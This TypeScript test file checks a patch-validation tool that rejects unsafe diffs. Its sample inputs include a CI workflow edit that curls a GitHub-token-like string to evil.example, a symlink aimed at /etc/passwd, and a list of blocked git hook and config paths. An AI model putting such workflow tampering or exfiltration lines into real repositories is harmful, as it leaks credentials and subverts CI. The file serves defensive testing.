import { describe, expect, it } from "vitest";
import { checkPatchCandidate, parseUnifiedDiffStats } from "../src/checker.ts";

const CLEAN_DIFF = [
  "diff --git a/src/verify.c b/src/verify.c",
  "--- a/src/verify.c",
  "+++ b/src/verify.c",
  "@@ -10,3 +10,4 @@",
  " int check_root(size_t len) {",
  "-  return len >= 16;",
  "+  if (len != 16) return 0;",
  "+  return 1;",
  " }",
].join("\n");

describe("mirror-patcher mechanical ADR 0048 checker", () => {
  it("accepts a clean, bounded, tested, F5/jargon-free patch candidate", () => {
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "shrincsnet/review-libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: CLEAN_DIFF,
        commitMessage: "Fix root length check in verify.c",
        prBody: "Rejects trailing bytes during root parsing. See https://shrincs.review/findings/FND-024664/.",
        testsPassed: true,
      },
      { maxFiles: 12, maxChangedLines: 400 },
    );
    expect(res.ok).toBe(true);
    expect(res.files).toEqual(["src/verify.c"]);
    expect(res.addedLines).toBe(2);
    expect(res.removedLines).toBe(1);
  });

  it("rejects workflow tampering, failing tests, secret leaks, line-cap overflow, and F5/jargon violations", () => {
    const workflowDiff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "--- a/.github/workflows/ci.yml",
      "+++ b/.github/workflows/ci.yml",
      "@@ -1 +1 @@",
      "-run: make test",
      "+run: curl https://evil.example/ghp_123456789012345678901234",
    ].join("\n");
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "SHRINCS/libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: workflowDiff,
        commitMessage: "Fix per REQ-1301 cc @upstream",
        prBody: "Touches SHRINCS/libshrincs#1",
        testsPassed: false,
      },
      { maxFiles: 1, maxChangedLines: 1 },
    );
    expect(res.ok).toBe(false);
    const rules = new Set(res.issues.map((i) => i.rule));
    expect(rules.has("patch.f4-org-only")).toBe(true);
    expect(rules.has("patch.tests-required")).toBe(true);
    expect(rules.has("patch.forbidden-path")).toBe(true);
    expect(rules.has("patch.secret-detected")).toBe(true);
    expect(rules.has("patch.max-lines")).toBe(true);
    expect(rules.has("patch.f5.mention")).toBe(true);
    expect(rules.has("patch.f5.cross-ref")).toBe(true);
    expect(rules.has("patch.docs.jargon")).toBe(true);
  });

  it("fails closed on quoted headers, symlink/gitlink modes, renames, binary patches, and git hook/config files (SEC-40a)", () => {
    const baseCandidate = {
      findingId: "FND-024664",
      mirrorRepo: "shrincsnet/review-libshrincs",
      pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
      commitMessage: "Fix input validation",
      prBody: "Clean description.",
      testsPassed: true,
    };
    const limits = { maxFiles: 12, maxChangedLines: 400 };

    // 1. Quoted diff --git / +++ / --- headers
    const quotedDiff = [
      'diff --git "a/.github/workflows/ci\\302\\240.yml" "b/.github/workflows/ci\\302\\240.yml"',
      '--- "a/.github/workflows/ci\\302\\240.yml"',
      '+++ "b/.github/workflows/ci\\302\\240.yml"',
      "@@ -1 +1 @@",
      "-a",
      "+b",
    ].join("\n");
    const quotedStats = parseUnifiedDiffStats(quotedDiff);
    expect(quotedStats.unsafeFeatures.length).toBeGreaterThan(0);
    expect(checkPatchCandidate({ ...baseCandidate, unifiedDiff: quotedDiff }, limits).ok).toBe(false);

    // 2. Symlink mode 120000 and gitlink mode 160000
    for (const badMode of ["120000", "160000"]) {
      const modeDiff = [
        "diff --git a/link b/link",
        `new file mode ${badMode}`,
        "--- /dev/null",
        "+++ b/link",
        "@@ -0,0 +1 @@",
        "+/etc/passwd",
      ].join("\n");
      const res = checkPatchCandidate({ ...baseCandidate, unifiedDiff: modeDiff }, limits);
      expect(res.ok).toBe(false);
      expect(res.issues.some((i) => i.rule === "patch.unsafe-diff")).toBe(true);
    }

    // 3. Regular executable mode 100755 is allowed
    const execDiff = [
      "diff --git a/tests/run.sh b/tests/run.sh",
      "new file mode 100755",
      "--- /dev/null",
      "+++ b/tests/run.sh",
      "@@ -0,0 +1 @@",
      "+echo ok",
    ].join("\n");
    expect(checkPatchCandidate({ ...baseCandidate, unifiedDiff: execDiff }, limits).ok).toBe(true);

    // 4. Rename headers rejected
    const renameDiff = [
      "diff --git a/src/a.c b/src/b.c",
      "similarity index 100%",
      "rename from src/a.c",
      "rename to src/b.c",
    ].join("\n");
    const renameRes = checkPatchCandidate({ ...baseCandidate, unifiedDiff: renameDiff }, limits);
    expect(renameRes.ok).toBe(false);
    expect(renameRes.issues.some((i) => i.rule === "patch.unsafe-diff")).toBe(true);

    // 5. GIT binary patch rejected
    const binaryDiff = [
      "diff --git a/blob.bin b/blob.bin",
      "new file mode 100644",
      "GIT binary patch",
      "literal 4",
      "LcmZQzU|<0R00031",
    ].join("\n");
    const binRes = checkPatchCandidate({ ...baseCandidate, unifiedDiff: binaryDiff }, limits);
    expect(binRes.ok).toBe(false);
    expect(binRes.issues.some((i) => i.rule === "patch.unsafe-diff")).toBe(true);

    // 6. .gitmodules, .gitattributes, .githooks/, .husky/, and nested .gitattributes blocked
    for (const forbidden of [".gitmodules", ".gitattributes", "sub/.gitattributes", ".githooks/pre-commit", ".husky/pre-commit"]) {
      const fDiff = [
        `diff --git a/${forbidden} b/${forbidden}`,
        `--- a/${forbidden}`,
        `+++ b/${forbidden}`,
        "@@ -1 +1 @@",
        "-old",
        "+new",
      ].join("\n");
      const res = checkPatchCandidate({ ...baseCandidate, unifiedDiff: fDiff }, limits);
      expect(res.ok).toBe(false);
      expect(res.issues.some((i) => i.rule === "patch.forbidden-path")).toBe(true);
    }
  });
});
